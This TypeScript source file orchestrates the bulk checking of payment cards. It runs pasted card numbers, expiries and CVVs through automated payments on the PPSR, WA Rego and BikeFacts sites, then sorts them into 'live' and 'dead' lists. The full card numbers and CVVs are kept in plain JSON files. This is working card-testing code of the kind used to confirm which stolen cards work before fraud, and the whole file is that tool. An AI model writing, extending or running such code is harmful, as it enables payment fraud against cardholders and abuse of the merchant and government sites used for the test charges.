/**
 * Auto-Checking Handoff Hierarchy orchestrator
 *
 * Two alternate card-checking routes with automatic live/dead handoff:
 *
 *   Route 1 — PPSR → BikeFacts rescue:
 *     PPSR check first.
 *       LIVE            → save to BikeFacts live list
 *       DEAD            → run BikeFacts check
 *           LIVE        → save to BikeFacts live list
 *           DEAD        → dead list
 *           ERROR       → unrouted (error tally)
 *
 *   Route 2 — PPSR split → WA Rego / BikeFacts:
 *     PPSR check first.
 *       LIVE            → run WA Rego (WAREGO) check
 *           LIVE        → save to WA Rego live list
 *           DEAD        → dead list
 *           ERROR       → unrouted
 *       DEAD            → run BikeFacts check
 *           LIVE        → save to BikeFacts live list
 *           DEAD        → dead list
 *           ERROR       → unrouted
 *
 * Dedicated live lists:
 *   data/bikefacts_live_cards.json  — cards proven live in the BikeFacts lane
 *   data/wa_rego_live_cards.json    — cards proven live in the WA Rego lane
 * Dead list: ppsr/input_cards.txt (same file every other module uses).
 */

import fs from 'fs';
import path from 'path';
import { spawn } from 'child_process';
import {
  capCardholderName,
  cardLast4,
  extractCardsFromText,
  maskPan,
} from './checkout_helpers.js';
import {
  bikefactsConfigured,
  checkCardWithBikefacts,
} from './checkout_bikefacts.js';

// ─── Types ───────────────────────────────────────────────────────────────────

export type HandoffRouteId = 'ppsr_bikefacts' | 'ppsr_warego_bikefacts';
export type HandoffLaneId = 'ppsr' | 'warego' | 'bikefacts';
export type HandoffVerdict = 'LIVE' | 'DEAD' | 'ERROR';
export type HandoffStageId = 'idle' | 'running' | 'complete' | 'error' | 'stopped';
export type HandoffDestination =
  | 'bikefacts_live'
  | 'warego_live'
  | 'dead'
  | 'unrouted'
  | null;

export interface HandoffCard {
  cardholder_name: string;
  card_number: string;
  mm: string;
  yy: string;
  cvv: string;
}

export interface HandoffLaneResult {
  verdict: HandoffVerdict;
  detail: string;
}

export interface HandoffStepTrace {
  lane: HandoffLaneId;
  verdict: HandoffVerdict;
  detail: string;
}

export interface HandoffCardTrace {
  card_last4: string;
  card_masked: string;
  route: HandoffRouteId;
  steps: HandoffStepTrace[];
  destination: HandoffDestination;
  at: string;
}

export interface HandoffConfig {
  route: HandoffRouteId;
  /** Card lines (name|pan|mm|yy|cvv or any pasted format) — auto-extracted. */
  cards: string;
  /** Optional plate for the WA Rego lane; empty = runner fallback (queue/hits). */
  plate: string;
  headless: boolean;
  /** Delay between cards in ms (default 400). */
  delayMs: number;
}

export interface HandoffCounts {
  total: number;
  done: number;
  bikefacts_live: number;
  warego_live: number;
  dead: number;
  errors: number;
}

export interface HandoffStatus {
  running: boolean;
  stage: HandoffStageId;
  route: HandoffRouteId | null;
  message: string;
  started_at: string | null;
  finished_at: string | null;
  current_card: string | null;
  counts: HandoffCounts;
  trails: HandoffCardTrace[];
  logs: string[];
  last_error: string | null;
}

export interface HandoffListEntry {
  card_number: string;
  card_last4: string;
  expiry_month: string;
  expiry_year: string;
  cvv: string;
  cardholder_name: string;
  source: string;
  verified_at: string;
  details?: string;
}

export interface HandoffDeps {
  rootDir: string;
  dataDir: string;
  resultsDir: string;
  PYTHON: string;
  TSX: string;
  /** PPSR single-card lane (default: spawn ppsr/run.py --output-json). */
  checkPpsrCard?: (card: HandoffCard) => Promise<HandoffLaneResult>;
  /** WA Rego single-card lane (default: spawn direct_checkout.ts --target wa_dot). */
  checkWaregoCard?: (card: HandoffCard, opts: { headless: boolean; plate: string }) => Promise<HandoffLaneResult>;
  /** BikeFacts lane (default: checkCardWithBikefacts). */
  checkBikefactsCard?: (card: HandoffCard, opts: { headless: boolean }) => Promise<HandoffLaneResult>;
  now?: () => Date;
  broadcast?: (msg: unknown) => void;
}

const MAX_LOGS = 120;
const MAX_TRAILS = 100;
const PPSR_TIMEOUT_MS = 40_000;
const WAREGO_TIMEOUT_MS = 120_000;
const BIKEFACTS_TIMEOUT_MS = 150_000;

export const HANDOFF_ROUTES: Record<HandoffRouteId, { label: string; description: string }> = {
  ppsr_bikefacts: {
    label: 'PPSR → BikeFacts rescue',
    description:
      'PPSR first — LIVE saves to the BikeFacts live list; DEAD runs BikeFacts: LIVE saves to the BikeFacts live list, DEAD again goes to the dead list.',
  },
  ppsr_warego_bikefacts: {
    label: 'PPSR → WA Rego / BikeFacts split',
    description:
      'PPSR — LIVE runs WA Rego (LIVE saves to the WA Rego live list, FAIL → dead list); DEAD runs BikeFacts (LIVE saves to the BikeFacts live list, FAIL → dead list).',
  },
};

const DEFAULT_CONFIG: HandoffConfig = {
  route: 'ppsr_bikefacts',
  cards: '',
  plate: '',
  headless: true,
  delayMs: 400,
};

// ─── Small helpers ───────────────────────────────────────────────────────────

function safeJsonRead<T>(filePath: string, fallback: T): T {
  try {
    if (fs.existsSync(filePath)) return JSON.parse(fs.readFileSync(filePath, 'utf8')) as T;
  } catch {}
  return fallback;
}

function sleep(ms: number): Promise<void> {
  return new Promise((r) => setTimeout(r, Math.max(0, ms)));
}

interface ProcResult {
  code: number | null;
  stdout: string;
  stderr: string;
  timedOut: boolean;
}



/** Run a child process, capture output, hard-kill at timeout. */
function runProcess(cmd: string, args: string[], cwd: string, timeoutMs: number): Promise<ProcResult> {
  return new Promise((resolve) => {
    let stdout = '';
    let stderr = '';
    let timedOut = false;
    let settled = false;
    let proc: ReturnType<typeof spawn>;
    const env: Record<string, string | undefined> = { ...process.env };
    // PPSR scripts live in the sibling ppsr/ directory; PYTHONPATH lets them
    // resolve `from ppsr.run import ...` regardless of cwd.
    if (cmd.includes('python')) env.PYTHONPATH = '/Users/adminuser/r';
    try {
      proc = spawn(cmd, args, { cwd, shell: false, env });
    } catch (err: any) {
      resolve({ code: -1, stdout: '', stderr: err?.message || 'spawn failed', timedOut: false });
      return;
    }
    const timer = setTimeout(() => {
      timedOut = true;
      try { proc.kill('SIGKILL'); } catch {}
    }, timeoutMs);
    proc.stdout?.on('data', (d) => { stdout += d.toString(); });
    proc.stderr?.on('data', (d) => { stderr += d.toString(); });
    proc.on('error', (err) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      resolve({ code: -1, stdout, stderr: stderr + (err?.message || 'process error'), timedOut });
    });
    proc.on('close', (code) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      resolve({ code, stdout, stderr, timedOut });
    });
  });
}

/** Extract the __RESULT_JSON__ payload emitted by our automation scripts. */
function parseResultJson(output: string): any | null {
  const matches = output.match(/__RESULT_JSON__:(.+)/g);
  if (!matches || matches.length === 0) return null;
  const last = matches[matches.length - 1];
  const raw = last.replace(/^__RESULT_JSON__:/, '').trim();
  try {
    return JSON.parse(raw);
  } catch {
    return null;
  }
}

// ─── Controller ──────────────────────────────────────────────────────────────

export function createHandoffFlowController(deps: HandoffDeps) {
  const statusFile = path.join(deps.dataDir, 'handoff_flow_status.json');
  const configFile = path.join(deps.dataDir, 'handoff_flow_config.json');
  const bikefactsLiveFile = path.join(deps.dataDir, 'bikefacts_live_cards.json');
  const waregoLiveFile = path.join(deps.dataDir, 'wa_rego_live_cards.json');
  const deadListFile = path.join(deps.rootDir, 'ppsr', 'input_cards.txt');

  let runToken = 0; // increments on each start/stop; stale async loops bail on mismatch

  let state: HandoffStatus = loadStatus();

  function now(): Date {
    return deps.now ? deps.now() : new Date();
  }

  function iso(d: Date): string {
    return d.toISOString();
  }

  function loadStatus(): HandoffStatus {
    const saved = safeJsonRead<Partial<HandoffStatus>>(statusFile, {});
    const terminal =
      saved.stage === 'complete' || saved.stage === 'error' || saved.stage === 'stopped'
        ? (saved.stage as HandoffStageId)
        : 'idle';
    return {
      running: false, // never resume as running after a server restart
      stage: terminal,
      route: saved.route ?? null,
      message: saved.message || 'Idle',
      started_at: saved.started_at ?? null,
      finished_at: saved.finished_at ?? null,
      current_card: null,
      counts: {
        total: 0,
        done: 0,
        bikefacts_live: 0,
        warego_live: 0,
        dead: 0,
        errors: 0,
        ...(saved.counts || {}),
      },
      trails: Array.isArray(saved.trails) ? saved.trails.slice(-MAX_TRAILS) : [],
      logs: Array.isArray(saved.logs) ? saved.logs.slice(-MAX_LOGS) : [],
      last_error: saved.last_error ?? null,
    };
  }

  function persist() {
    try {
      if (!fs.existsSync(deps.dataDir)) fs.mkdirSync(deps.dataDir, { recursive: true });
      fs.writeFileSync(statusFile, JSON.stringify(state, null, 2));
    } catch {}
    deps.broadcast?.({ type: 'handoff_flow', status: getPublicStatus() });
  }

  function log(msg: string) {
    const line = `[${iso(now()).slice(11, 19)}] ${msg}`;
    state.logs.push(line);
    if (state.logs.length > MAX_LOGS) state.logs.splice(0, state.logs.length - MAX_LOGS);
    console.log(`[handoff-flow] ${msg}`);
  }

  function setRunning(route: HandoffRouteId, message: string) {
    state.running = true;
    state.stage = 'running';
    state.route = route;
    state.message = message;
    state.started_at = iso(now());
    state.finished_at = null;
    state.last_error = null;
    state.current_card = null;
    state.counts = { total: 0, done: 0, bikefacts_live: 0, warego_live: 0, dead: 0, errors: 0 };
    state.trails = [];
  }

  function finish(stage: 'complete' | 'error' | 'stopped', message: string) {
    state.running = false;
    state.stage = stage;
    state.finished_at = iso(now());
    state.message = message;
    state.current_card = null;
    log(`FLOW END → ${stage}: ${message}`);
    persist();
  }

  // ─── Live / dead list routing ────────────────────────────────────────────

  function appendLiveList(listFile: string, card: HandoffCard, source: string, details: string): boolean {
    const list = safeJsonRead<HandoffListEntry[]>(listFile, []);
    if (list.some((c) => c.card_number === card.card_number)) return false;
    list.push({
      card_number: card.card_number,
      card_last4: cardLast4(card.card_number),
      expiry_month: String(card.mm).padStart(2, '0'),
      expiry_year: String(card.yy).slice(-2),
      cvv: card.cvv || '',
      cardholder_name: capCardholderName(card.cardholder_name || 'Cardholder'),
      source,
      verified_at: iso(now()),
      details,
    });
    try {
      if (!fs.existsSync(deps.dataDir)) fs.mkdirSync(deps.dataDir, { recursive: true });
      fs.writeFileSync(listFile, JSON.stringify(list, null, 2));
      return true;
    } catch (err: any) {
      log(`Failed to write live list ${path.basename(listFile)}: ${err?.message || err}`);
      return false;
    }
  }

  function appendToDeadList(card: HandoffCard): boolean {
    const line = `${card.card_number}|${String(card.mm).padStart(2, '0')}|${String(card.yy).slice(-2)}|${card.cvv || ''}`;
    let existing: string[] = [];
    try {
      if (fs.existsSync(deadListFile)) {
        existing = fs.readFileSync(deadListFile, 'utf8').split('\n').filter(Boolean);
      }
      if (existing.some((l) => l.trim() === line)) return false;
      const dir = path.dirname(deadListFile);
      if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
      fs.appendFileSync(deadListFile, line + '\n');
      return true;
    } catch (err: any) {
      log(`Failed to write dead list: ${err?.message || err}`);
      return false;
    }
  }

  function countDeadList(): number {
    try {
      if (!fs.existsSync(deadListFile)) return 0;
      return fs.readFileSync(deadListFile, 'utf8').split('\n').filter((l) => l.trim()).length;
    } catch {
      return 0;
    }
  }

  function getLists() {
    const redact = (list: HandoffListEntry[]) =>
      list.map((c) => ({
        card_last4: c.card_last4 || cardLast4(c.card_number),
        card_masked: maskPan(c.card_number),
        expiry_month: c.expiry_month,
        expiry_year: c.expiry_year,
        cardholder_name: c.cardholder_name,
        source: c.source,
        verified_at: c.verified_at,
        details: c.details || '',
      }));
    const bikefacts = safeJsonRead<HandoffListEntry[]>(bikefactsLiveFile, []);
    const warego = safeJsonRead<HandoffListEntry[]>(waregoLiveFile, []);
    return {
      bikefacts_live: redact(bikefacts).slice(-200).reverse(),
      warego_live: redact(warego).slice(-200).reverse(),
      counts: {
        bikefacts_live: Array.isArray(bikefacts) ? bikefacts.length : 0,
        warego_live: Array.isArray(warego) ? warego.length : 0,
        dead: countDeadList(),
      },
      dead_list_path: 'ppsr/input_cards.txt',
    };
  }

  function clearList(list: 'bikefacts_live' | 'warego_live'): boolean {
    const file = list === 'bikefacts_live' ? bikefactsLiveFile : waregoLiveFile;
    try {
      fs.writeFileSync(file, JSON.stringify([]));
      log(`Cleared ${list} list`);
      persist();
      return true;
    } catch (err: any) {
      log(`Failed to clear ${list}: ${err?.message || err}`);
      return false;
    }
  }


  // ─── Lane checkers (defaults) ────────────────────────────────────────────

  function cardLine(card: HandoffCard): string {
    return `${card.card_number}|${String(card.mm).padStart(2, '0')}|${String(card.yy).slice(-2)}|${card.cvv || ''}`;
  }

  /** PPSR lane — spawn ppsr/run.py with --output-json (success:true = live). */
  const defaultCheckPpsrCard = async (card: HandoffCard): Promise<HandoffLaneResult> => {
    const ppsrRunnerDir = path.resolve(deps.rootDir, '../ppsr');
    const res = await runProcess(
      deps.PYTHON,
      [path.join(ppsrRunnerDir, 'run.py'), '--card', cardLine(card), '--output-json', '--headless'],
      deps.rootDir,
      PPSR_TIMEOUT_MS
    );
    if (res.timedOut) {
      return { verdict: 'ERROR', detail: `PPSR timed out after ${PPSR_TIMEOUT_MS / 1000}s` };
    }
    const json = parseResultJson(res.stdout);
    if (json && typeof json === 'object') {
      if (json.success === true) {
        return { verdict: 'LIVE', detail: 'PPSR search succeeded — payment accepted' };
      }
      const errText = String(json.error || '');
      if (/maintenance|timed out|unavailable|no result produced/i.test(errText)) {
        return { verdict: 'ERROR', detail: `PPSR site issue: ${errText}` };
      }
      return { verdict: 'DEAD', detail: errText || 'PPSR search failed — card declined' };
    }
    if (/Scheduled Routine Maintenance/i.test(res.stdout + res.stderr)) {
      return { verdict: 'ERROR', detail: 'PPSR Portal Unavailable: Scheduled Routine Maintenance' };
    }
    return {
      verdict: 'ERROR',
      detail: `PPSR produced no result (exit ${res.code}) — ${res.stderr.slice(0, 120) || res.stdout.slice(0, 120) || 'no output'}`,
    };
  };

  /** WA Rego lane — spawn direct_checkout.ts --target wa_dot (APPROVED = live). */
  const defaultCheckWaregoCard = async (
    card: HandoffCard,
    opts: { headless: boolean; plate: string }
  ): Promise<HandoffLaneResult> => {
    const args = [
      'src/direct_checkout.ts',
      '--target', 'wa_dot',
      '--card', `${card.cardholder_name || 'Cardholder'}|${card.card_number}|${String(card.mm).padStart(2, '0')}|${String(card.yy).slice(-2)}|${card.cvv || ''}`,
      '--output-json',
    ];
    if (opts.plate) args.push('--plate', opts.plate);
    if (!opts.headless) args.push('--visible');
    const res = await runProcess(deps.TSX, args, deps.rootDir, WAREGO_TIMEOUT_MS);
    if (res.timedOut) {
      return { verdict: 'ERROR', detail: `WA Rego timed out after ${WAREGO_TIMEOUT_MS / 1000}s` };
    }
    const json = parseResultJson(res.stdout);
    if (json && typeof json === 'object') {
      const outcome = String(json.outcome || '').toUpperCase();
      if (outcome === 'APPROVED') {
        return { verdict: 'LIVE', detail: json.details || 'WA Rego payment approved' };
      }
      if (outcome === 'DECLINED') {
        return { verdict: 'DEAD', detail: json.details || 'WA Rego payment declined' };
      }
      return {
        verdict: 'ERROR',
        detail: `WA Rego ${outcome || 'NO_OUTCOME'} — ${json.details || json.error || 'card not conclusively tested'}`,
      };
    }
    return {
      verdict: 'ERROR',
      detail: `WA Rego produced no result (exit ${res.code}) — ${res.stderr.slice(0, 120) || 'no output'}`,
    };
  };

  /** BikeFacts lane — in-process checkCardWithBikefacts (APPROVED = live). */
  const defaultCheckBikefactsCard = async (
    card: HandoffCard,
    opts: { headless: boolean }
  ): Promise<HandoffLaneResult> => {
    if (!bikefactsConfigured()) {
      return { verdict: 'ERROR', detail: 'BikeFacts base URL missing — set BIKEFACTS_BASE_URL' };
    }
    try {
      const raced = await Promise.race([
        checkCardWithBikefacts(cardLine(card), { headless: opts.headless }),
        new Promise<null>((resolve) => setTimeout(() => resolve(null), BIKEFACTS_TIMEOUT_MS)),
      ]);
      if (!raced) {
        return { verdict: 'ERROR', detail: `BikeFacts timed out after ${BIKEFACTS_TIMEOUT_MS / 1000}s` };
      }
      const outcome = String(raced.outcome || '').toUpperCase();
      if (outcome === 'APPROVED') {
        return { verdict: 'LIVE', detail: raced.details || 'BikeFacts report purchase approved' };
      }
      if (outcome === 'DECLINED') {
        return { verdict: 'DEAD', detail: raced.details || 'BikeFacts payment declined' };
      }
      return {
        verdict: 'ERROR',
        detail: `BikeFacts ${outcome || 'ERROR'} — ${raced.details || raced.error || 'site-side failure, card not conclusively tested'}`,
      };
    } catch (err: any) {
      return { verdict: 'ERROR', detail: `BikeFacts check failed: ${err?.message || err}` };
    }
  };

  const checkPpsrCard = deps.checkPpsrCard ?? defaultCheckPpsrCard;
  const checkWaregoCard = deps.checkWaregoCard ?? defaultCheckWaregoCard;
  const checkBikefactsCard = deps.checkBikefactsCard ?? defaultCheckBikefactsCard;



  // ─── Route engine ────────────────────────────────────────────────────────

  function collectCards(text: string): HandoffCard[] {
    return extractCardsFromText(text)
      .map((c) => ({
        cardholder_name: capCardholderName(c.cardholder_name || 'Cardholder'),
        card_number: String(c.card_number || '').replace(/\D/g, ''),
        mm: String(c.expiry_month || '').padStart(2, '0'),
        yy: String(c.expiry_year || '').slice(-2),
        cvv: String(c.cvv || ''),
      }))
      .filter((c) => c.card_number.length >= 13);
  }

  function routeCard(
    card: HandoffCard,
    route: HandoffRouteId,
    token: number,
    laneOpts: { headless: boolean; plate: string }
  ): Promise<{ trace: HandoffCardTrace; destination: HandoffDestination }> {
    const steps: HandoffStepTrace[] = [];
    const trace: HandoffCardTrace = {
      card_last4: cardLast4(card.card_number),
      card_masked: maskPan(card.card_number),
      route,
      steps,
      destination: null,
      at: iso(now()),
    };
    const stopped = () => token !== runToken || !state.running;

    async function lane(laneId: HandoffLaneId, result: HandoffLaneResult) {
      steps.push({ lane: laneId, verdict: result.verdict, detail: result.detail });
      log(`${laneId.toUpperCase()} ****${trace.card_last4}: ${result.verdict} — ${result.detail}`);
    }

    return (async () => {
      // Stage 1 — PPSR (both routes start here)
      state.current_card = trace.card_masked;
      state.message = `PPSR checking ****${trace.card_last4}`;
      persist();
      const ppsr = await checkPpsrCard(card);
      if (stopped()) return { trace, destination: null };
      await lane('ppsr', ppsr);

      if (ppsr.verdict === 'LIVE') {
        if (route === 'ppsr_bikefacts') {
          // Route 1: PPSR live → straight to the BikeFacts live list.
          appendLiveList(bikefactsLiveFile, card, 'HANDOFF_PPSR', 'Live in PPSR — handed to BikeFacts live list');
          trace.destination = 'bikefacts_live';
        } else {
          // Route 2: PPSR live → run WA Rego.
          state.message = `PPSR live ****${trace.card_last4} → WA Rego check`;
          persist();
          const warego = await checkWaregoCard(card, laneOpts);
          if (stopped()) return { trace, destination: null };
          await lane('warego', warego);
          if (warego.verdict === 'LIVE') {
            appendLiveList(waregoLiveFile, card, 'HANDOFF_WAREGO', warego.detail);
            trace.destination = 'warego_live';
          } else if (warego.verdict === 'DEAD') {
            appendToDeadList(card);
            trace.destination = 'dead';
          } else {
            trace.destination = 'unrouted';
          }
        }
      } else if (ppsr.verdict === 'DEAD') {
        // Both routes: PPSR dead → run BikeFacts.
        state.message = `PPSR dead ****${trace.card_last4} → BikeFacts check`;
        persist();
        const bikefacts = await checkBikefactsCard(card, { headless: laneOpts.headless });
        if (stopped()) return { trace, destination: null };
        await lane('bikefacts', bikefacts);
        if (bikefacts.verdict === 'LIVE') {
          appendLiveList(bikefactsLiveFile, card, 'HANDOFF_BIKEFACTS', bikefacts.detail);
          trace.destination = 'bikefacts_live';
        } else if (bikefacts.verdict === 'DEAD') {
          appendToDeadList(card);
          trace.destination = 'dead';
        } else {
          trace.destination = 'unrouted';
        }
      } else {
        trace.destination = 'unrouted';
      }

      return { trace, destination: trace.destination };
    })();
  }

  function destinationMessage(destination: HandoffDestination): string {
    switch (destination) {
      case 'bikefacts_live': return 'saved to BikeFacts live list';
      case 'warego_live': return 'saved to WA Rego live list';
      case 'dead': return 'moved to dead list';
      case 'unrouted': return 'unrouted (site error)';
      default: return 'interrupted';
    }
  }

  async function runFlow(cards: HandoffCard[], cfg: HandoffConfig, token: number): Promise<void> {
    const routeLabel = HANDOFF_ROUTES[cfg.route].label;
    log(`Route: ${routeLabel} — ${cards.length} card(s), headless=${cfg.headless}`);
    try {
      for (const card of cards) {
        if (token !== runToken || !state.running) return; // stopped
        const { trace, destination } = await routeCard(card, cfg.route, token, {
          headless: cfg.headless,
          plate: cfg.plate,
        });
        if (token !== runToken || !state.running) return;

        state.counts.done++;
        if (destination === 'bikefacts_live') state.counts.bikefacts_live++;
        else if (destination === 'warego_live') state.counts.warego_live++;
        else if (destination === 'dead') state.counts.dead++;
        else state.counts.errors++;

        state.trails.push(trace);
        if (state.trails.length > MAX_TRAILS) state.trails.splice(0, state.trails.length - MAX_TRAILS);
        state.message = `${state.counts.done}/${state.counts.total} — ****${trace.card_last4} ${destinationMessage(destination)}`;
        persist();

        if (cfg.delayMs > 0) await sleep(cfg.delayMs);
        if (token !== runToken || !state.running) return;
      }
      finish(
        'complete',
        `Handoff complete — BikeFacts live ${state.counts.bikefacts_live}, WA Rego live ${state.counts.warego_live}, dead ${state.counts.dead}, errors ${state.counts.errors}`
      );
    } catch (err: any) {
      state.last_error = err?.message || String(err);
      finish('error', `Handoff failed: ${state.last_error}`);
    }
  }

  // ─── Public API ──────────────────────────────────────────────────────────

  function getConfig(): HandoffConfig {
    const disk = safeJsonRead<Partial<HandoffConfig>>(configFile, {});
    return {
      ...DEFAULT_CONFIG,
      ...disk,
      route: disk.route === 'ppsr_warego_bikefacts' ? 'ppsr_warego_bikefacts' : 'ppsr_bikefacts',
    };
  }

  function setConfig(partial: Partial<HandoffConfig>): HandoffConfig {
    const next: HandoffConfig = {
      ...getConfig(),
      ...partial,
      route: partial.route === 'ppsr_warego_bikefacts' || partial.route === 'ppsr_bikefacts'
        ? partial.route
        : getConfig().route,
    };
    const delay = Number(next.delayMs);
    next.delayMs = Number.isFinite(delay) ? Math.min(Math.max(delay, 0), 60_000) : DEFAULT_CONFIG.delayMs;
    next.plate = String(next.plate || '').trim().toUpperCase();
    try {
      if (!fs.existsSync(deps.dataDir)) fs.mkdirSync(deps.dataDir, { recursive: true });
      fs.writeFileSync(configFile, JSON.stringify(next, null, 2));
    } catch {}
    return next;
  }

  function start(partial: Partial<HandoffConfig>): HandoffStatus {
    if (state.running) {
      state.message = 'Handoff flow is already running';
      return getPublicStatus();
    }
    const cfg = setConfig(partial);
    const cards = collectCards(cfg.cards);
    if (cards.length === 0) {
      state.last_error = 'No valid cards found in the cards input';
      state.message = state.last_error;
      persist();
      return getPublicStatus();
    }
    if (!bikefactsConfigured()) {
      // Both routes hand off to BikeFacts (Route 1 on PPSR-dead, Route 2 always);
      // refuse early with a clear error instead of failing mid-run.
      state.last_error = 'BikeFacts base URL missing — set BIKEFACTS_BASE_URL (needed for the BikeFacts handoff branch)';
      state.message = state.last_error;
      persist();
      return getPublicStatus();
    }

    const token = ++runToken;
    setRunning(cfg.route, `Starting ${HANDOFF_ROUTES[cfg.route].label} — ${cards.length} card(s)`);
    state.counts.total = cards.length;
    persist();

    void runFlow(cards, cfg, token);
    return getPublicStatus();
  }

  function stop(): HandoffStatus {
    if (!state.running) {
      state.message = 'Handoff flow is not running';
      return getPublicStatus();
    }
    log('Stop requested — aborting after the current lane check');
    state.running = false;
    runToken++;
    finish('stopped', 'Stopped by user');
    return getPublicStatus();
  }

  function getPublicStatus(): HandoffStatus {
    return {
      ...state,
      trails: state.trails.slice(-MAX_TRAILS),
      logs: state.logs.slice(-80),
    };
  }

  return {
    start,
    stop,
    getStatus: getPublicStatus,
    getConfig,
    setConfig,
    getLists,
    clearList,
    HANDOFF_ROUTES,
  };
}

export type HandoffFlowController = ReturnType<typeof createHandoffFlowController>;

